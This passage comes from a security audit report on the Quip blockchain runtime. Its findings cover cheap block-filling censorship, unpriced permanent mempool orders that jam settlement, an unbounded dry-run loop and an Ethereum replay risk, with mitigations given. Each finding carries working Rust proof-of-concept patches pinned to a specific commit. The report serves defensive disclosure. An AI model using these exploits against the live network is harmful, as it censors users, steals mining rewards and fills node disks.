+        // JUMPDEST; PUSH1 0; JUMP -> infinite loop executed as the constructor.
+        const LOOP_INIT_CODE: [u8; 4] = [0x5b, 0x60, 0x00, 0x56];
+
+        // Any id ending in twelve 0xEE bytes is mapped statelessly: no signature.
+        fn eth_origin() -> AccountId32 {
+            let mut b = [0u8; 32];
+            b[20..].copy_from_slice(&[0xEE; 12]);
+            AccountId32::new(b)
+        }
+
+        fn dry_run_instantiate(weight_limit: Weight) -> bool {
+            let mut ext = sp_io::TestExternalities::new(
+                RuntimeGenesisConfig::default().build_storage().unwrap(),
+            );
+            ext.execute_with(|| {
+                System::set_block_number(1);
+                let origin = eth_origin();
+                // Fund the origin so the constructor ED charge is not the blocker.
+                let _ = <Balances as Currency<AccountId>>::deposit_creating(&origin, 1_000 * UNIT);
+                let res = Revive::bare_instantiate(
+                    RuntimeOrigin::signed(origin),
+                    U256::zero(),
+                    TransactionLimits::WeightAndDeposit { weight_limit, deposit_limit: u128::MAX },
+                    Code::Upload(LOOP_INIT_CODE.to_vec()),
+                    Vec::new(),
+                    None,
+                    &ExecConfig::<Runtime>::new_substrate_tx().with_dry_run(Default::default()),
+                );
+                res.result.is_err()
+            })
+        }
+
+        // Control: a small weight limit is enforced -> OutOfGas, returns fast.
+        assert!(
+            dry_run_instantiate(Weight::from_parts(10_000, 10_000)),
+            "a bounded weight limit must stop the loop (OutOfGas)",
+        );
+
+        // Attack: Weight::MAX defeats the stop test, so the dry-run never returns.
+        let handle = std::thread::spawn(|| {
+            let _ = dry_run_instantiate(Weight::MAX);
+        });
+        std::thread::sleep(Duration::from_secs(20));
+        assert!(
+            !handle.is_finished(),
+            "Weight::MAX dry-run returned; expected an unbounded loop",
+        );
+    }
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```

<a id="w3-005"></a>

### W3-005: Block space costs 1 planck per byte, so anyone can fill every block for almost free

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `005-block-space-costs-1-planck-per-byte-so-anyone-can-fill-every.md` |

Block space costs 1 planck per byte, so anyone can fill every block for almost free

#### Summary

Quip charges almost nothing for the bytes in a transaction: 100 million times less per byte than the SDK's own reference runtime. For about 0.001 QUIP, one account can fill a whole block with junk, about 400,000 times cheaper than it should be. Repeated every block, this shuts out all Ethereum (MetaMask) transactions and all native transactions that do not tip, and adds about 56 GB of permanent data to every node per day.

#### Description

The runtime prices transaction bytes with [`LengthToFee = IdentityFee<Balance>`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L380). Each byte costs 1 planck, which is 10^-12 QUIP.

The SDK's own [pallet-revive reference runtime](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/dev-node/runtime/src/lib.rs#L338-L350) uses the same fee setup as Quip except for this one line. It charges 10^8 planck per byte.

|                   | Price per byte | Cost to fill one block |
| ------------------ | -------------- | ---------------------- |
| Quip               | 1 planck       | 0.000989 QUIP          |
| SDK reference      | 10^8 planck    | 393 QUIP               |
| Quip is cheaper by | 100,000,000x   | about 400,000x         |

A block has room for about 3.93 MB of normal transactions ([block length](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L91-96)). One transaction can take all of it. The PoC uses a `transfer_allow_death` whose destination is a 3.9 MB `MultiAddress::Raw` blob. The address never resolves, so the transfer fails, but the fee is still charged and the bytes stay in the block.

The block producer orders transactions by [priority](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/transaction-payment/src/lib.rs#L871-L911), which is the tip times how many copies of the transaction would fit in a block. For a block-sized transaction that count is 1. A 5,000 planck tip therefore outranks a zero-tip native transfer.

Ethereum transactions are always built with a [zero tip](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/evm/runtime.rs#L359-L364), and a higher gas price cannot raise their priority. The stock Quip miner also submits proofs with a [zero tip](https://gitlab.com/quip.network/quip-protocol/-/blob/f6bf5bb0e9ee33073dbf31b01de25722238686b4/crates/quip-coordinator/src/chain/real.rs#L507).

Once the filler is in, every other normal transaction fails with `ExhaustsResources` and waits. The attacker sends a new filler every block. Fees are [burned](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L377), so the block producer gains nothing by leaving it out.

Nodes keep every block body by [default](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/cli/src/params/pruning_params.rs#L60-L66). Filling every block adds about 56.6 GB per day to each node.

The same censorship can steal rewards. A miner who keeps every block filled shuts out the stock miner's zero-tip proofs and includes its own [proof](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L1046) with a higher tip. It then collects every [qblock reward](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/lib.rs#L631-636) for about 0.1 QUIP of filler per 100-block round, against a 1 QUIP reward.&#x20;

In the compute mempool, an order closes at most [100 blocks](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L602) after its [first solution](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lifecycle.rs#L13). A solver who submits first and then censors rivals for that window is the only solver, so it takes the whole reward on a [`SingleBest`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1790-1793) order.

#### Impact (High)

For about 14 QUIP per day, one account can block every Ethereum transaction and every zero-tip native transaction, including mining proofs from the stock miner, for as long as it keeps paying. A miner or solver can use the same censorship to take qblock rewards and winner-take-all compute rewards from honest competitors. It also grows every node's disk by about 56 GB per day.

#### Mitigation

- Charge a real byte price. For example, `MICRO_UNIT` (10^6 planck) per byte makes a full block cost about 3.9 QUIP, while a normal 1.7 KB transfer pays under 0.002 QUIP in byte fees.

```diff
 parameter_types! {
     pub FeeMultiplier: Multiplier = Multiplier::one();
+    pub const TransactionByteFee: Balance = MICRO_UNIT;
 }
-    type LengthToFee = IdentityFee<Balance>;
+    type LengthToFee = frame_support::weights::ConstantMultiplier<Balance, TransactionByteFee>;
```

#### Proof of Concept

The patch adds one test to `mod tests` in `runtime/src/lib.rs`. It runs against the real runtime configuration at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`.

The test builds a 3.93 MB junk transfer, a zero-tip native transfer and a signed Ethereum transfer. It shows that the junk costs 0.000989 QUIP and has the highest priority (5,001 against 2,258 and 1,429). It then shows that once the junk is included, both transfers are rejected with `ExhaustsResources`.

Apply it with `git apply poc.patch` from the repository root, then run `cargo test -p quip-protocol-runtime --lib poc_block_bytes_cost_one_planck -- --nocapture`.

```diff
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index 51d6e8d..e28c1ff 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1645,6 +1645,154 @@ mod tests {
             );
         });
     }
+    /// PoC: block bytes cost 1 planck each, so one junk transfer fills the block for ~0.001 QUIP.
+    #[test]
+    fn poc_block_bytes_cost_one_planck() {
+        use frame_support::{
+            dispatch::DispatchClass,
+            traits::{Currency, Get},
+        };
+        use pallet_revive::evm::{Account as EthAccount, GenericTransaction};
+        use sp_core::{H160, U256};
+        use sp_runtime::{
+            transaction_validity::TransactionSource, ApplyExtrinsicResult, DispatchError,
+            MultiAddress, TransactionOutcome,
+        };
+
+        let sign = |pair: &HybridPair, call: RuntimeCall, tip: Balance| -> UncheckedExtrinsic {
+            let tx_ext = native_tx_extension(generic::Era::Immortal, 0, tip);
+            let payload = SignedPayload::new(call.clone(), tx_ext.clone()).unwrap();
+            let signature = payload.using_encoded(|e| HybridTxSignature::sign(pair, e));
+            let who = account_id_from_public(&pair.public());
+            generic::UncheckedExtrinsic::new_signed(call, Address::Id(who), signature, tx_ext).into()
+        };
+        // Transaction-pool priority, read through the runtime's own validation.
+        let priority = |xt: &UncheckedExtrinsic| -> u64 {
+            frame_support::storage::with_transaction(|| {
+                let validity = Executive::validate_transaction(
+                    TransactionSource::External,
+                    xt.clone(),
+                    System::parent_hash(),
+                );
+                TransactionOutcome::Rollback(Ok::<_, DispatchError>(validity))
+            })
+            .unwrap()
+            .expect("valid transaction")
+            .priority
+        };
+
+        let mut ext =
+            sp_io::TestExternalities::new(RuntimeGenesisConfig::default().build_storage().unwrap());
+        ext.execute_with(|| {
+            // Block 1 with the empty-header overhead counted, as in a real block.
+            let genesis = frame_system::BlockHash::<Runtime>::get(0);
+            System::initialize(&1, &genesis, &Default::default());
+
+            let attacker = HybridPair::from_string("//Attacker", None).unwrap();
+            let victim = HybridPair::from_string("//Victim", None).unwrap();
+            let eth_user = EthAccount::default();
+            for who in [
+                account_id_from_public(&attacker.public()),
+                account_id_from_public(&victim.public()),
+                eth_user.substrate_account(),
+            ] {
+                let _ = <Balances as Currency<AccountId>>::make_free_balance_be(&who, 10 * UNIT);
+            }
+
+            // 1. One byte costs one planck.
+            assert_eq!(TransactionPayment::length_to_fee(1_000_000), 1_000_000);
+
+            // 2. A junk transfer (unresolvable Raw address) that fills the Normal byte budget but 64 bytes.
+            let normal_max = *configs::RuntimeBlockLength::get().max.get(DispatchClass::Normal);
+            let target = (normal_max - System::block_size() - 64) as usize;
+            let filler_of = |n: usize| {
+                sign(
+                    &attacker,
+                    RuntimeCall::Balances(BalancesCall::transfer_allow_death {
+                        dest: MultiAddress::Raw(vec![0u8; n]),
+                        value: 0,
+                    }),
+                    5_000,
+                )
+            };
+            let probe = filler_of(target - 2_000).encode().len();
+            let filler = filler_of(target - 2_000 + target - probe);
+            let filler_len = filler.encode().len();
+            assert_eq!(filler_len, target);
+            let fee = TransactionPayment::query_info(filler.clone(), filler_len as u32).partial_fee;
+            let reference = filler_len as Balance * 100_000_000; // SDK pallet-revive reference byte price
+            println!(
+                "filler: {filler_len} bytes, fee {fee} planck ({:.6} QUIP); at 1e8 planck/byte the bytes alone cost {} QUIP ({}x more)",
+                fee as f64 / UNIT as f64,
+                reference / UNIT,
+                reference / fee
+            );
+            println!(
+                "every block for a day (14,400 blocks): {:.1} QUIP, {:.1} GB of block data",
+                (fee + 5_000) as f64 * 14_400.0 / UNIT as f64,
+                filler_len as f64 * 14_400.0 / 1e9
+            );
+            assert!(fee < 2 * UNIT / 1_000);
+
+            // 3. Victims: a zero-tip native transfer and an Ethereum transfer (tip is always 0).
+            let victim_xt = sign(
+                &victim,
+                RuntimeCall::Balances(BalancesCall::transfer_keep_alive {
+                    dest: MultiAddress::Id(account_id_from_public(&attacker.public())),
+                    value: UNIT,
+                }),
+                0,
+            );
+            let mut tx = GenericTransaction {
+                from: Some(eth_user.address()),
+                to: Some(H160::from([1u8; 20])),
+                chain_id: Some(<Runtime as pallet_revive::Config>::ChainId::get().into()),
+                ..Default::default()
+            };
+            // Gas estimate only; roll back whatever the dry run writes.
+            let dry_run = frame_support::storage::with_transaction(|| {
+                let estimate = Revive::dry_run_eth_transact(tx.clone(), Default::default());
+                TransactionOutcome::Rollback(Ok::<_, DispatchError>(estimate))
+            })
+            .unwrap()
+            .expect("dry run");
+            tx.gas = Some(dry_run.eth_gas);
+            tx.gas_price = Some(Revive::evm_base_fee());
+            tx.nonce = Some(U256::zero());
+            let signed = eth_user.sign_transaction(tx.try_into_unsigned().unwrap());
+            let eth_xt: UncheckedExtrinsic = generic::UncheckedExtrinsic::new_bare(
+                RuntimeCall::Revive(pallet_revive::Call::eth_transact {
+                    payload: signed.signed_payload(),
+                }),
+            )
+            .into();
+
+            let (p_filler, p_victim, p_eth) =
+                (priority(&filler), priority(&victim_xt), priority(&eth_xt));
+            println!(
+                "priority: filler {p_filler} (tip 5,000 planck), native transfer {p_victim} ({} bytes, tip 0), Ethereum transfer {p_eth} ({} bytes, tip always 0)",
+                victim_xt.encode().len(),
+                eth_xt.encode().len()
+            );
+            assert!(p_filler > p_victim && p_filler > p_eth);
+
+            // 4. The filler goes first: its call fails but the fee is kept, and nothing else fits.
+            let attacker_id = account_id_from_public(&attacker.public());
+            let free = || <Balances as Currency<AccountId>>::free_balance(&attacker_id);
+            let before = free();
+            assert_eq!(Executive::apply_extrinsic(filler), Ok(Err(DispatchError::CannotLookup)));
+            let paid = before - free();
+            println!("attacker paid {paid} planck (fee + tip) although the transfer failed");
+            assert!(paid > 0 && paid <= fee + 5_000);
+            println!("block size after filler: {} of {normal_max} bytes", System::block_size());
+            let exhausted: ApplyExtrinsicResult =
+                Err(InvalidTransaction::ExhaustsResources.into());
+            assert_eq!(Executive::apply_extrinsic(victim_xt), exhausted);
+            assert_eq!(Executive::apply_extrinsic(eth_xt), exhausted);
+            println!("native and Ethereum transfers both rejected: ExhaustsResources");
+        });
+    }
+
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```

<a id="w3-006"></a>

### W3-006: Unpriced 640 KB job orders are stored forever, bloating chain state and freezing mempool settlement

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `006-unpriced-640-kb-job-orders-are-stored-forever-bloating-chain.md` |

Unpriced 640 KB job orders are stored forever, bloating chain state and freezing mempool settlement

#### Summary

Anyone can post compute jobs of up to 640 KB that stay in chain state forever. The poster pays only a tiny fee, and the 1 QUIP reward they lock comes back to them. Spamming these orders grows every node's storage by about 55 GB per day. Posting more than 8 orders per block also jams the expiry queue, so honest refunds and payouts wait for as long as the spam continues.

#### Description

Each job order stores its full Ising problem inline in [`JobOrders`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L304), up to about 640 KB. [`do_propose_job`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1135-1227) only [reserves the reward](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1200), and there is no storage deposit.

No code path ever deletes a `JobOrder`. [`finalise_order`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1699-1701), [`claim_reward`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L725-727) and [`reclaim_order`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L761-763) only change the status and write the full payload back.

```rust
// pallets/quantum-compute-mempool/src/lib.rs:1699-1701 (finalise_order, commit 28e2436e)
order.status = types::OrderStatus::Expired;
JobOrders::<T>::insert(order_id, &order);   // full 640 KB payload kept
OpenOrders::<T>::remove(order_id);          // only the small index entry is removed
```

Quip already charges for this kind of storage elsewhere. [`pallet-xqvm`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L542) holds a per-byte deposit at the [chain storage price](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L574-583) for stored programs. At that price a 640 KB order would lock about 6.6 QUIP, about 900x undercharging what it actually pays in fees, yet the mempool charges no deposit at all.

Each max-size order costs about 0.0073 QUIP in fees, so six per block cost about 630 QUIP per day. The pallet's own [weight check](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/weights.rs#L188) guarantees that a max-size proposal fits in a block. Fees never rise under load, because the runtime uses a [constant fee multiplier](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L381).

The attacker always gets the 1 QUIP reward back. They make each order unsolvable with `Bid { miners: Some([self]) }` or `max_energy_milli = Some(i64::MIN)`, then reclaim it after expiry. The [32 orders per account](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L603) cap is no barrier, because proxies give one key as many accounts as it needs.

| Node type                                | State added per day | 1 TB disk full in |
| ---------------------------------------- | ------------------- | ----------------- |
| Every full node                          | \~55 GB             | \~18 days         |
| Archive node (how Quip's validators run) | \~220 GB            | \~4 to 5 days     |

Settlement has a second, separate problem. Payouts and refunds require the `Expired` status ([here](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L690) and [here](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L753)), and only a per-block cleanup step sets it. [`finalise_expired_orders`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1654-1682) handles at most [8 orders per block](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/types.rs#L10). An attacker who posts more than 8 cheap, empty orders per block can grow this queue without limit.

Until the queue catches up, honest refunds, solver payouts and proposer slots stay frozen, although nothing is lost.

[`open_order_ids`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1012-1036) reads and decodes every open order before it applies its `limit`. It is a free [runtime API](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/apis.rs#L319), so one tiny request can make a node read about 3.84 GB.

Quip's [public RPC endpoints](https://gitlab.com/quip.network/nodes.quip.network/-/blob/49859ca7ec9c4f3eebe9cce6308a5e3f98f09b0b/README.md#L447) expose this call. Under the [official deployment](https://gitlab.com/quip.network/nodes.quip.network/-/blob/49859ca7ec9c4f3eebe9cce6308a5e3f98f09b0b/docker-compose.yml#L232-243), they are validators running in archive mode, and they make up 3 of the 9 validators in the live set. On archive nodes, `archive_v1_call` runs the scan on the node's shared async worker threads, so a few concurrent calls could stall that validator's networking.

#### Impact (Medium)

For about 630 QUIP per day, any funded account can grow every node's state by about 55 GB per day, and Quip's archive-mode validators by about 220 GB per day, so their disks can fill within days. The same attacker can freeze all mempool refunds and payouts for as long as they keep the expiry queue full, although no funds are stolen.

#### Mitigation

- Charge a per-byte storage deposit in `do_propose_job` using `StorageDepositPerByte` and `StorageDepositPerItem`, as `pallet-xqvm` already does.
- Delete the `JobOrder` and its side maps (`OrderSolutions`, `OrderFrontRunner`, `OrderTopSolvers`, `OrderPayeeRequirements`) once an order closes. This is safe because `claim_reward` and `reclaim_order` already fail with `OrderNotFound` for a missing order.
- Let anyone finalise an order whose expiry has passed, or finalise it inside `claim_reward` and `reclaim_order`, so the 8-per-block cleanup cannot block settlement.
- Make `open_order_ids` stop once it has `limit` results, and check status and expiry before decoding the full payload, for example from a small separate index.

#### Proof of Concept

The patch below adds one test to the existing `mod tests` of `runtime/src/lib.rs`. It runs against the real runtime configuration at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`.

It shows that a max-size order pays about 900 times less than the chain's storage price, that six of them fit in one block, and that a one-result `open_order_ids` call reads all 3.8 MB of them.

It then shows every reward reclaimed while the full 3.8 MB of payload stays in storage. Finally, 16 cheap orders per block outpace the 8-per-block drain, so an honest order due at block 61 is still frozen at block 100 and is only refunded after block 119.

The test passes at `28e2436e`, measuring a 904x undercharge, a 3.84 MB read for a one-result `open_order_ids` call, and an honest order finalised 58 blocks late. Apply it from the repository root with `git apply poc.patch`, then run with `SKIP_WASM_BUILD=1 cargo test -p quip-protocol-runtime --lib poc_mempool_unpriced -- --nocapture`.

```diff
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index 51d6e8d..842a238 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1645,6 +1645,198 @@ mod tests {
             );
         });
     }
+
+    /// PoC: unpriced, permanent mempool orders and an 8-per-block settlement drain.
+    #[test]
+    fn poc_mempool_unpriced_permanent_orders_and_settlement_backlog() {
+        use frame_support::{
+            assert_noop, assert_ok,
+            traits::{Currency, Hooks},
+            BoundedVec,
+        };
+        use pallet_quantum_compute_mempool::{
+            types::{Formulation, IsingParams, JobMode, OrderStatus, ResultDelivery, RewardResolution},
+            Error as MempoolError, JobOrders, NextExpiryBucket, NextOrderId,
+        };
+
+        type Params = IsingParams<
+            BoundedVec<u32, configs::QuantumMaxNodes>,
+            BoundedVec<(u32, u32), configs::QuantumMaxEdges>,
+            BoundedVec<i32, configs::QuantumMaxNodes>,
+            BoundedVec<i32, configs::QuantumMaxEdges>,
+        >;
+        // Unsolvable (max_energy = i64::MIN), so the reward always comes back. `salt` keeps payloads distinct.
+        fn ising(n: u32, e: u32, salt: i32) -> Params {
+            IsingParams {
+                nodes: (0..n).collect::<Vec<_>>().try_into().unwrap(),
+                edges: (0..e).map(|i| (i % n, (i + 1) % n)).collect::<Vec<_>>().try_into().unwrap(),
+                h_values: (0..n).map(|i| if i == 0 { salt } else { 0 }).collect::<Vec<_>>().try_into().unwrap(),
+                j_values: vec![-1_000; e as usize].try_into().unwrap(),
+                max_energy_milli: Some(i64::MIN),
+                min_diversity_milli: None,
+                min_solutions: None,
+            }
+        }
+        let stored_len = |id: u64| {
+            frame_support::storage::unhashed::get_raw(&JobOrders::<Runtime>::hashed_key_for(id))
+                .map_or(0, |value| value.len())
+        };
+
+        let mut ext =
+            sp_io::TestExternalities::new(RuntimeGenesisConfig::default().build_storage().unwrap());
+        let attacker_pair = HybridPair::from_string("//Attacker", None).unwrap();
+        let attacker = account_id_from_public(&attacker_pair.public());
+
+        // 1. Undercharge: a max-size order pays ~1000x less than the chain's storage price.
+        let spec_id = ext.execute_with(|| {
+            System::set_block_number(1);
+            // Canonical spec, seeded at genesis on the live chain.
+            assert_ok!(QuantumComputeMempool::register_job_spec(
+                RuntimeOrigin::root(),
+                attacker.clone(),
+                QuantumComputeMempool::default_ising_spec_name(),
+                Formulation::Ising,
+                None,
+                None,
+            ));
+            let spec_id = QuantumComputeMempool::default_ising_spec_id();
+            <Balances as Currency<AccountId>>::make_free_balance_be(&attacker, 1_000 * UNIT);
+
+            let propose_max = |nonce: u32| {
+                let call: RuntimeCall = pallet_quantum_compute_mempool::Call::propose_job {
+                    spec_id,
+                    ising_params: ising(5_000, 50_000, nonce as i32),
+                    reward: UNIT,
+                    mode: JobMode::Open,
+                    resolution: RewardResolution::SingleBest,
+                    deadline_blocks: 1,
+                    block_wait: 0,
+                    delivery: ResultDelivery::OnChainOnly,
+                }
+                .into();
+                signed_test_extrinsic(&attacker_pair, Address::Id(attacker.clone()), call, nonce)
+            };
+
+            let xt = propose_max(0);
+            let len = xt.encode().len() as u32;
+            let fee = TransactionPayment::query_info(xt.clone(), len).partial_fee;
+            assert!(fee < UNIT / 100);
+            assert_ok!(Executive::apply_extrinsic(xt).unwrap());
+            // Price the stored payload like pallet-xqvm does: per item + per byte.
+            let stored = stored_len(0) as Balance;
+            let storage_price = configs::StorageDepositPerItem::get()
+                + configs::StorageDepositPerByte::get() * stored;
+            println!(
+                "max-size order: {len} byte tx, {stored} bytes stored, fee {fee} planck vs storage price {storage_price} planck: {}x undercharged",
+                storage_price / fee
+            );
+            assert!(storage_price / fee > 850);
+
+            for nonce in 1..6 {
+                assert_ok!(Executive::apply_extrinsic(propose_max(nonce)).unwrap());
+            }
+            // 7th rejected only by block length.
+            assert_eq!(
+                Executive::apply_extrinsic(propose_max(6)),
+                Err(InvalidTransaction::ExhaustsResources.into())
+            );
+            spec_id
+        });
+
+        // 2. open_order_ids(None, 1) reads every open order in full.
+        ext.commit_all().unwrap();
+        let (ids, proof) = ext.execute_and_prove(|| QuantumComputeMempool::open_order_ids(None, 1));
+        let bytes_read: usize = proof.iter_nodes().map(|node| node.len()).sum();
+        println!("open_order_ids(None, 1) returned {ids:?} after reading {bytes_read} bytes");
+        assert_eq!(ids, vec![0]);
+        assert!(bytes_read > 6 * 640_000);
+
+        // 3. Bloat: rewards reclaimed in full, 640 KB payloads stay forever.
+        ext.execute_with(|| {
+            System::set_block_number(2);
+            QuantumComputeMempool::on_initialize(2);
+            for id in 0..6 {
+                assert_ok!(QuantumComputeMempool::reclaim_order(
+                    RuntimeOrigin::signed(attacker.clone()),
+                    id
+                ));
+                assert_eq!(JobOrders::<Runtime>::get(id).unwrap().status, OrderStatus::Closed);
+                assert!(stored_len(id) > 640_000);
+            }
+            assert_eq!(Balances::reserved_balance(&attacker), 0);
+            println!("after reclaim: {} bytes of order payload still stored", (0..6).map(stored_len).sum::<usize>());
+        });
+
+        // 4. Janitor blockage: 16 cheap orders/block outpace the 8/block drain.
+        ext.execute_with(|| {
+            let honest = AccountId::new([7; 32]);
+            let spammers: Vec<AccountId> =
+                (0..64u8).map(|i| AccountId::new([100 + i; 32])).collect();
+            for who in spammers.iter().chain(core::iter::once(&honest)) {
+                <Balances as Currency<AccountId>>::make_free_balance_be(who, 100 * UNIT);
+            }
+            let propose = |who: &AccountId, params: Params, deadline: u32| {
+                QuantumComputeMempool::propose_job(
+                    RuntimeOrigin::signed(who.clone()),
+                    spec_id,
+                    params,
+                    UNIT,
+                    JobMode::Open,
+                    RewardResolution::SingleBest,
+                    deadline,
+                    0,
+                    ResultDelivery::OnChainOnly,
+                )
+            };
+            let run_block = |now: u32| {
+                System::set_block_number(now);
+                QuantumComputeMempool::on_initialize(now);
+            };
+
+            let mut spam = 0usize;
+            for now in 3..=60 {
+                run_block(now);
+                for _ in 0..16 {
+                    assert_ok!(propose(&spammers[spam / 32], ising(0, 0, 0), 0));
+                    spam += 1;
+                }
+            }
+            // Honest order due at block 61.
+            let honest_id = NextOrderId::<Runtime>::get();
+            assert_ok!(propose(&honest, IsingParams { max_energy_milli: None, ..ising(2, 1, 0) }, 1));
+            let due = 61;
+
+            // Still frozen 40 blocks after it is due.
+            for now in 61..=100 {
+                run_block(now);
+            }
+            println!(
+                "block 100: honest order due at block {due}, drain cursor at bucket {}",
+                NextExpiryBucket::<Runtime>::get()
+            );
+            assert_eq!(JobOrders::<Runtime>::get(honest_id).unwrap().status, OrderStatus::Opened);
+            assert!(NextExpiryBucket::<Runtime>::get() < due);
+            assert_noop!(
+                QuantumComputeMempool::reclaim_order(RuntimeOrigin::signed(honest.clone()), honest_id),
+                MempoolError::<Runtime>::OrderNotExpired
+            );
+
+            // Delayed, not lost.
+            let mut now = 100;
+            while JobOrders::<Runtime>::get(honest_id).unwrap().status == OrderStatus::Opened {
+                now += 1;
+                run_block(now);
+                assert!(now < 1_000);
+            }
+            println!("honest order finalised at block {now}, {} blocks after it was due", now - due);
+            assert!(now - due >= 50);
+            assert_ok!(QuantumComputeMempool::reclaim_order(
+                RuntimeOrigin::signed(honest.clone()),
+                honest_id
+            ));
+            assert_eq!(Balances::reserved_balance(&honest), 0);
+        });
+    }
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```

<a id="w3-007"></a>

### W3-007: Restarting the chain from a fresh genesis lets anyone replay every user's old Ethereum transactions

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `007-restarting-the-chain-from-a-fresh-genesis-lets-anyone-replay.md` |

Restarting the chain from a fresh genesis lets anyone replay every user's old Ethereum transactions

#### Summary

The chain accepts Ethereum-format transactions, and the only thing that ties one of them to a network is its chain id, which Quip hard-codes per network. If a network is ever started again from a fresh genesis, every account's transaction counter restarts at zero while the chain id stays the same, so anyone can resubmit a user's old signed transactions as soon as that user's address holds funds again. Each replay pays the old recipient again out of the user's new balance, and the user also pays the fee. The testnet has already been restarted this way, and the mainnet chain id is fixed in the same way.

This is a 'just incase' report. We don't suspect mainnet will ever be restarted in the same manner that allows for transaction replay.

#### Description

The runtime accepts Ethereum transactions through `pallet-revive` so that MetaMask and other wallets work. A wallet signs the nonce, gas, recipient, value, data and chain id, and nothing else ([signature.rs:144-181](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/evm/api/signature.rs#L144-L181)). No genesis hash is part of what the user signs.

Anyone can submit the signed bytes inside an unsigned `eth_transact` extrinsic. The runtime recovers the signer and turns the payload directly into a signed extrinsic for the signer's account `H160 || 0xEE x 12` ([runtime.rs:137-150](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/evm/runtime.rs#L137-L150), [runtime.rs:313-366](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/evm/runtime.rs#L313-L366)).

